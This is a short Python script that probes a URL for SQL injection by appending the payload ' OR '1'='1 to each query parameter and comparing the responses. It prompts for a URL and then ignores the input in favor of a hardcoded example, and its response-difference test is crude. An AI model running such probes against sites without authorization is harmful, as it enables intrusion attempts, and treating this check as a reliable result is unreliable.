import requests
url = input("Enter url :")
def is_vulnerable(url):
    # Example payload to test
    payload = "' OR '1'='1"
    
    if "?" not in url:
        print("⚠️ URL must contain a parameter, e.g. ?id=1")
        return False

    param_part = url.split("?")[1]
    base_url = url.split("?")[0]

    # Split and rebuild parameters with injection
    params = {}
    for pair in param_part.split("&"):
        key, val = pair.split("=")
        params[key] = val + payload

    try:
        normal_resp = requests.get(url)
        injected_resp = requests.get(base_url, params=params)

        if injected_resp.text != normal_resp.text:
            print("[!!!] Possible SQL Injection vulnerability detected!")
            return True
        else:
            print("[✓] No immediate signs of vulnerability.")
            return False

    except Exception as e:
        print(f"Request failed: {e}")
        return False

# Example usage
test_url = "http://example.com/product?id=1"
is_vulnerable(test_url)